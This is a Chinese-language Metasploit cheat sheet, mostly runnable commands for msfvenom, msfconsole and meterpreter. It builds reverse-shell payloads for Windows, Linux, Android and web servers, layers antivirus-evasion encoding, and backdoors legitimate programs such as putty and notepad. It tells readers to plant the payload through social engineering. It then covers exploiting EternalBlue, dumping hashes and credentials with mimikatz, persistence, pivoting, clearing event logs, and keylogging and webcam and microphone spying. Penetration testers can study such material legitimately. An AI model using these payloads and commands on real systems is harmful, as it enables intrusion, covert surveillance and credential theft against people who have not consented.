# **· mefvenom**

> 基本命令格式

`msfvenom` 的基本命令格式如下：

```bash
msfvenom -p <payload> LHOST=<your_ip> LPORT=<your_port> [options] -f <format> -o <output_file>
```

- `-p, --payload`：指定使用的 payload。
- `LHOST/LPORT`：payload 的参数，必须指定。
- `-f, --format`：指定输出格式（如 exe, sh, apk, raw）。
- `-o, --out`：指定输出的文件名。
- `-e, --encoder`：指定使用的编码器（如 x86/shikata_ga_nai）。
- `-i, --iterations`：指定编码的迭代次数。
- `-a, --arch`：指定目标平台架构（如 x86, x64）。
- `--platform`：指定目标平台（如 Windows, Linux, Android）。

------

## ( 一 ) Windows

> **目标：** 生成一个 Meterpreter shell 的 Windows 文件 。

### 1. 反向连接载荷`*`（目标连接我们）

```bash
# x86 (32位)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f exe -o payload_x86.exe
msfvenom -p windows/shell/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f exe -o shell_x86.exe

# x64 (64位)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f exe -o payload_x64.exe
msfvenom -p windows/x64/shell/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f exe -o shell_x64.exe
```

### 2. 正向连接载荷（我们连接目标）

```bash
msfvenom -p windows/meterpreter/bind_tcp LHOST=10.0.0.104 LPORT=4444 -f exe -o bind_payload.exe
msfvenom -p windows/x64/meterpreter/bind_tcp LPORT=4444 -f exe -o bind_x64.exe
```

### 3. HTTPS/SSL载荷（加密通信）

```bash
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.0.104 LPORT=443 -f exe -o https_payload.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.0.104 LPORT=443 -f exe -o https_x64.exe
```

### 4. HTTP载荷（通过HTTP协议）

```bash
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.0.104 LPORT=80 -f exe -o http_payload.exe
```

### 5. 带编码器的载荷

```bash
# 使用 shikata_ga_nai 编码器（多次迭代）
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -e x86/shikata_ga_nai -i 10 -f exe -o encoded_payload.exe

# 常用编码器：
# - x86/shikata_ga_nai    # 最流行的编码器
# - x86/call4_dword_xor   # 
# - x86/jmp_call_additive #
# - x64/xor_dynamic       # x64编码器

# 避免坏字符
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -b "\x00\x0a\x0d" -f exe -o badchar_payload.exe
```

###  6. 使用现有PE文件作为模板

```bash
# 注入到正常程序中（-k参数保持原程序功能）
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -x /usr/share/windows-binaries/plink.exe -k -f exe -o backdoored_plink.exe

# 替换整个程序
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -x /usr/share/windows-binaries/putty.exe -f exe -o malicious_putty.exe
```

### 7. DLL文件

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f dll -o payload.dll

# 生成DLL并指定入口点
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f dll -o evil.dll --arch x86 --platform windows
```

###  8. 脚本类型

```bash
# PowerShell
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f psh -o payload.ps1

# PowerShell反射式加载
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.0.104 LPORT=443 -f psh-reflection -o powershell_reflect.ps1

# VBS脚本
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f vbs -o payload.vbs

# JScript
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f js_le -o payload.js

# HTA (HTML Application)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f hta-psh -o payload.hta
```

9. ### Web相关

```bash
# ASP
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f asp -o shell.asp

# ASPX
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f aspx -o shell.aspx

# JSP
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o shell.jsp

# WAR文件
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f war -o shell.war
```

### 10. 免杀组合

#### 多重编码

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -e x86/shikata_ga_nai -i 5 -f raw | msfvenom -e x86/call4_dword_xor -i 3 -f raw | msfvenom -e x86/jmp_call_additive -i 3 -f exe -o multi_encoded.exe
```

#### 自定义模板+编码

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 \
-x /usr/share/windows-binaries/notepad.exe \
-e x86/shikata_ga_nai -i 7 \
-f exe -k \
-o notepad_backdoor.exe
```

#### 使用嵌入式载荷

```bash
# 生成DLL并嵌入到正常的安装程序中
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 \
-f dll -o inject.dll

# 然后使用类似rundll32或反射式DLL注入技术
```

### 11. 示例

```bash
msfvenom -p windows/x64/meterpreter/reverse_https \
LHOST=10.0.0.104 \
LPORT=443 \
-e x64/xor_dynamic \
-i 5 \
-b "\x00\x0a\x0d" \
-x /usr/share/windows-binaries/calc.exe \
-k \
-f exe \
-o final_payload.exe
```

------

## ( 二 ) Linux

> **目标：** 生成一个反向 Shell 的 Linux 可执行文件 (.elf)。

### 1. 反向连接载荷（目标连接我们）

```bash
# x86 (32位)
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o payload_x86.elf
msfvenom -p linux/x86/shell/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o shell_x86.elf

# x64 (64位)
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o payload_x64.elf
msfvenom -p linux/x64/shell/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o shell_x64.elf
```

### 2. 正向连接载荷（我们连接目标）

```bash
msfvenom -p linux/x86/meterpreter/bind_tcp LPORT=4444 -f elf -o bind_payload.elf
msfvenom -p linux/x64/meterpreter/bind_tcp LPORT=4444 -f elf -o bind_x64.elf
```

### 3. 高级反向连接载荷

```bash
# IPv6支持
msfvenom -p linux/x86/meterpreter/reverse_ipv6_tcp LHOST=2001:db8::1 LPORT=4444 -f elf -o ipv6_payload.elf

# 反弹Bash shell
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o bash_reverse.elf
```

### 4. ELF可执行文件（Linux标准格式）

```bash
# 基本ELF
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o payload.elf

# 添加可执行权限
chmod +x payload.elf

# 静态编译（减少依赖）
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f elf -o static_payload.elf --platform linux -a x86 --smallest
```

### 5. Shell脚本

```bash
# Bash脚本
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f bash -o payload.sh

# Perl脚本
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f pl -o payload.pl

# Python脚本
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f py -o payload.py

# Ruby脚本
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f rb -o payload.rb
```

### 6. Shellcode格式

```bash
# C语言数组
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f c -o shellcode.c

# Python格式
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f python -o shellcode.py

# Ruby格式
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f ruby -o shellcode.rb

# Perl格式
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f perl -o shellcode.pl

# Java格式
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f java -o shellcode.java

# 原始二进制
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o shellcode.bin
```

### 7. 其他格式

```bash
# C源代码（可直接编译）
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f c -o shellcode.c

# Base64编码
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f base64 -o payload.b64

# 十六进制
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f hex -o payload.hex
```

### 8. 使用编码器

```bash
# x86编码器
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -e x86/shikata_ga_nai -i 3 -f elf -o encoded.elf

# x64编码器
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -e x64/xor -i 3 -f elf -o encoded_x64.elf

# 多重编码
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 \
-e x86/shikata_ga_nai -i 5 \
-f raw | msfvenom -e x86/call4_dword_xor -i 3 -f elf -o multi_encoded.elf
```

### 9. 避免坏字符

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp \
LHOST=10.0.0.104 \
LPORT=4444 \
-b "\x00\x0a\x0d" \
-f elf \
-o clean_payload.elf
```

### 10. Web载荷

```bash
# PHP反向shell
msfvenom -p php/meterpreter_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o shell.php

# PHP Meterpreter
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o meterpreter.php

# JSP反向shell
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o shell.jsp

# WAR文件
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f war -o shell.war
```

### 11. Python载荷

```bash
# Python Meterpreter
msfvenom -p python/meterpreter/reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o meterpreter.py

# Python反向shell
msfvenom -p python/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f raw -o reverse_shell.py
```

### 12. Node.js载荷

```bash
msfvenom -p nodejs/shell_reverse_tcp LHOST=10.0.0.104 LPORT=4444 -f js -o shell.js
```

### 13. 示例

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp \
LHOST=10.0.0.104 \
LPORT=4444 \
-e x64/xor \
-i 5 \
-b "\x00" \
-f elf \
-o linux_reverse.elf
```

------

## ( 三 ) Android

> **目标：** 生成一个 Android 应用 (.apk)，安装运行后会得到一个 Meterpreter 会话。

**常用命令：**

```bash
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -o android_payload.apk
```

- `-p android/meterpreter/reverse_tcp`: 指定 Android 平台的 payload。
- 默认输出格式就是 `apk`，所以可以省略 `-f apk`。

**重要提示：**
生成的 APK 需要**重新签名**才能在大多数安卓设备上安装（除非关闭了安全验证）。你可以使用 `keytool` 和 `jarsigner` 来签名。或者，使用一种更高级的方法：**将 payload 注入到已有的合法 APK 中**（使用 `msfvenom` 的 `-x` 参数），但这更复杂。

------

## ( 四 )如何使用生成的Payload

> 仅仅生成木马文件是不够的，你还需要在攻击机上**启动对应的监听器**，等待目标运行木马后回连。
>

**步骤如下：**

1. **在 MSF 中启动监听器：**

   ```bash
   msfconsole
   use exploit/multi/handler
   set PAYLOAD <payload_used>  # 设置为你生成木马时使用的 payload
   set LHOST 192.168.1.100
   set LPORT 4444
   run
   ```

   **示例：** 如果你生成的是 `windows/x64/meterpreter/reverse_tcp`，则这样设置：

   ```bash
   msf6 > use exploit/multi/handler
   msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
   msf6 exploit(multi/handler) > set LHOST 192.168.1.100
   msf6 exploit(multi/handler) > set LPORT 4444
   msf6 exploit(multi/handler) > run
   ```

2. **将生成的木马文件（如 win_payload.exe）通过某种方式（社工、文件上传等）放到目标机器上并诱使其执行。**

   ```text
   [*] Started reverse TCP handler on 192.168.1.100:4444
   [*] Sending stage (200774 bytes) to 192.168.1.123
   [*] Meterpreter session 1 opened (192.168.1.100:4444 -> 192.168.1.123:49123) at 2023-10-27 10:00:00 -0400
   
   meterpreter >
   ```

`Liunx`

```bash
msfconsole
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp  # 根据你的载荷设置
set LHOST 10.0.0.104
set LPORT 4444
set ExitOnSession false
set EnableStageEncoding true
set StageEncoder x64/xor_dynamic
exploit -j -z
```



---

# **· mfsconsole**

## 信息收集

在 `msfconsole` 内外都可以进行，这是成功的基础。

- **目的：** 发现目标、识别开放端口、运行服务、操作系统版本等信息。
- **常用工具：** `nmap`, `netcat`, MSF 辅助模块等。

**在 msfconsole 内使用辅助模块：**

```bash
# 查找可用的扫描模块
search portscan

# 使用 TCP 端口扫描模块
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.1.0/24  # 设置目标IP段
set PORTS 1-1000          # 设置要扫描的端口范围
set THREADS 20            # 设置线程数加快扫描
run

# 使用 SMB 版本扫描模块，识别Windows系统信息
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.1.123
run
```

------

## 选择并配置攻击模块

> 根据第一阶段发现的信息（如发现目标开启了 445 端口并运行了 SMB 服务），选择一个合适的漏洞利用模块。
>

**方法A：使用 MSF 内置的漏洞利用模块 (Exploit)**

```bash
# 1. 搜索相关漏洞利用模块（例如针对 SMB 的永恒之蓝）
search ms17-010

# 2. 使用找到的模块
use exploit/windows/smb/ms17_010_eternalblue

# 3. 显示需要设置的参数
show options

# 4. 设置必要参数
set RHOSTS 192.168.1.123     # 目标IP
set LHOST 192.168.1.100     # 你的IP（用于反向连接）

# 5. （可选）设置Payload和高级选项
set PAYLOAD windows/x64/meterpreter/reverse_tcp # 默认通常已设置好
set LPORT 4444              # 监听端口

# 6. 运行攻击
run
# 或者使用 `exploit` 命令
# exploit -j                # -j 选项表示在后台作业中运行
```

**方法B：使用自定义的 Payload（通过 msfvenom 生成）**
如果已经用 `msfvenom` 生成了 `payload.exe`，那么您不需要在 `msfconsole` 里选择 `exploit` 模块，而是需要设置一个**监听器**来接收反向连接。

------

## 设置监听器

这是接收 `msfvenom` 生成的反向连接 Payload 的必备步骤。

```bash
# 1. 启动多路处理器模块
use exploit/multi/handler

# 2. 设置参数，必须与生成Payload时使用的参数完全一致！
set PAYLOAD windows/x64/meterpreter/reverse_tcp # 必须一致
set LHOST 192.168.1.100                         # 必须一致
set LPORT 4444                                  # 必须一致

# 3. 运行监听器
run
# 或 exploit -j
```

> 现在，一旦目标机器上的 `payload.exe` 被执行， MSF 控制台就会收到一个 **Meterpreter** 会话。
>

------

## 后渗透攻击 

> 获得 Shell 或 Meterpreter 会话才是真正工作的开始。Meterpreter 是功能更强大的高级 Shell。
>

**常用 Meterpreter 命令：**

**系统信息收集：**

```bash
sysinfo           # 查看目标系统信息
run post/windows/gather/win_privs # 查看当前权限
```

**权限提升 (Privilege Escalation):**

```bash
getsystem         # 尝试自动提权到 SYSTEM 权限
# 或者使用提权模块
background        # 将当前会话放到后台（快捷键 Ctrl+Z）
use post/windows/escalate/bypassuac
set SESSION 1
run
```

**密码哈希抓取：**

```bash
hashdump          # 从SAM数据库中导出密码哈希
# 或者使用更强大的模块
run post/windows/gather/smart_hashdump
```

- 获取的哈希可用于 **Pass-The-Hash** 攻击或破解。

**文件系统操作：**

```bash
pwd               # 查看当前工作目录
ls                # 列出文件
download C:\\users\\admin\\desktop\\file.txt /tmp/  # 下载文件
upload /tmp/malicious.exe C:\\windows\\temp\\       # 上传文件
```

**持久化 (Persistence):**

```bash
run post/windows/manage/persistence_exe OPTIONS=/S PAYLOAD=windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=443
# 或者使用Meterpreter的`persistence`脚本
run persistence -X -i 5 -p 443 -r 192.168.1.100
# -X 开机自启， -i 5秒重连间隔， -p 端口， -r 你的IP
```

**内网横向移动：**

- **添加路由：** 如果目标处于内网，您需要让 MSF 能够访问其所在子网。

  ```bash
  run post/multi/manage/autoroute SUBNET=192.168.2.0/24 # 发现新网段后
  background
  ```

- **使用 Socks 代理：**

  ```bash
  use auxiliary/server/socks_proxy
  set VERSION 4a
  run
  # 然后配置你的攻击工具（如浏览器、nmap）通过本机1080端口进行代理扫描
  ```

- **端口转发：**

  ```bash
  portfwd add -l 3389 -p 3389 -r 192.168.2.10 # 将内网主机 192.168.2.10 的3389端口转发到本地的3389端口
  # 然后就可以用 rdesktop 127.0.0.1 来连接它的远程桌面了
  ```

7. **清理痕迹 (Cleaning Up):**

   ```bash
   clearev           # 清除Windows中的应用程序、系统和安全日志
   # 注意：谨慎使用，在授权测试中有时需要保留日志以供审计方审查。
   ```

------

## 会话管理

- **查看所有会话：** `sessions -l`
- **与指定会话交互：** `sessions -i <session_id>` 
- **杀死一个会话：** `sessions -k <session_id>`
- **杀死所有会话：**`sessions -k`
- **将会话放到后台：** `background`

---

# **· meterpreter**

## 基本系统命令

```bash
sysinfo              # 查看目标系统信息
getuid               # 查看当前权限
getpid               # 查看当前进程ID
ps                   # 查看运行进程列表
kill <PID>           # 结束指定进程
shell                # 进入系统命令行
exit / quit          # 退出meterpreter会话
background           # 后台运行当前会话
sessions -l          # 查看所有会话
sessions -i <ID>     # 进入指定会话
run post/windows/gather/enum_patches  # 查看补丁列表
```

## 文件系统操作

```bash
pwd / getwd          # 查看当前目录
cd <目录>            # 切换目录
ls / dir             # 列出目录内容
cat <文件>           # 查看文件内容
download <远程> <本地> # 下载文件
upload <本地> <远程> # 上传文件
edit <文件>          # 编辑文件（vim）
rm / del <文件>      # 删除文件
mkdir <目录>         # 创建目录
rmdir <目录>         # 删除目录
search -f <文件名>    # 搜索文件
execute -f <文件路径>    # 执行文件
execute -H              # 隐藏窗口（无界面）
execute -a <参数>       # 传递命令行参数
execute -i              # 与进程交互
execute -m              # 从内存执行
execute -t              # 使用当前进程的token
execute -s              # 在指定会话中执行
execute -d <伪装进程名>  # 设置伪装进程名
```

## 网络命令

```bash
ipconfig / ifconfig  # 查看网络配置
arp                  # 查看ARP缓存
netstat              # 查看网络连接
route                # 查看路由表
portfwd              # 端口转发
```

## 提权相关

```bash
getsystem            # 尝试提权到SYSTEM
steal_token <PID>     # 令牌窃取
migrate <PID>         # 进程迁移
run post/windows/escalate/getsystem  # 提权模块
run post/multi/recon/local_exploit_suggester  # 建议本地漏洞
```

## 权限维持

```bash
run persistence -h   # 持久化后门
migrate <PID>        # 迁移到其他进程
run post/windows/manage/migrate      # 自动迁移
```

## 系统信息

```bash
run post/windows/gather/checkvm      # 检查虚拟机环境
run post/linux/gather/checkvm        # Linux检查虚拟机
run scraper                          # 收集所有信息
hashdump                             # 导出密码哈希
run post/windows/gather/hashdump     # 哈希导出模块
run post/windows/gather/credentials/credential_collector  # 凭证收集
```

## 用户信息

```bash
getprivs             # 查看当前权限
run post/windows/gather/enum_logged_on_users  # 枚举登录用户
run post/windows/gather/enum_applications     # 枚举安装程序
```

## 网络信息

```bash
run post/windows/gather/enum_tcp     # 枚举TCP连接
run netenum -h                       # 网络枚举
run arp_scanner -h                   # ARP扫描
```

## 屏幕控制

```bash
screenshot           # 截取屏幕
use espia            # 加载espia模块
screengrab           # 截屏（需要espia）
run vnc              # VNC远程控制
run post/windows/manage/webcam       # 摄像头控制
```

## 键盘记录

```bash
keyscan_start        # 开始键盘记录
keyscan_dump         # 转储击键记录
keyscan_stop         # 停止键盘记录
```

## 内网渗透

```bash
run autoroute -s <子网>              # 添加路由
run autoroute -p                     # 查看路由表
run post/windows/manage/autoroute    # 自动路由
run auxiliary/server/socks4a         # 开启socks代理
```

## 横向移动

```bash
psexec               # psexec模块
psexec_psh           # PowerShell版本的psexec
run exploit/windows/smb/psexec       # 使用psexec
```

## 凭证窃取

```bash
use kiwi              # 加载mimikatz模块
creds_all             # 获取所有凭证
lsa_dump_sam          # 导出SAM
lsa_dump_secrets      # 导出LSA机密
```

## 时间操作

```bash
idletime             # 查看用户空闲时间
timestomp            # 修改文件时间属性
```

## 音频控制

```bash
record_mic           # 录制麦克风
webcam_list          # 列出摄像头
webcam_snap          # 摄像头快照
webcam_stream        # 摄像头实时流
```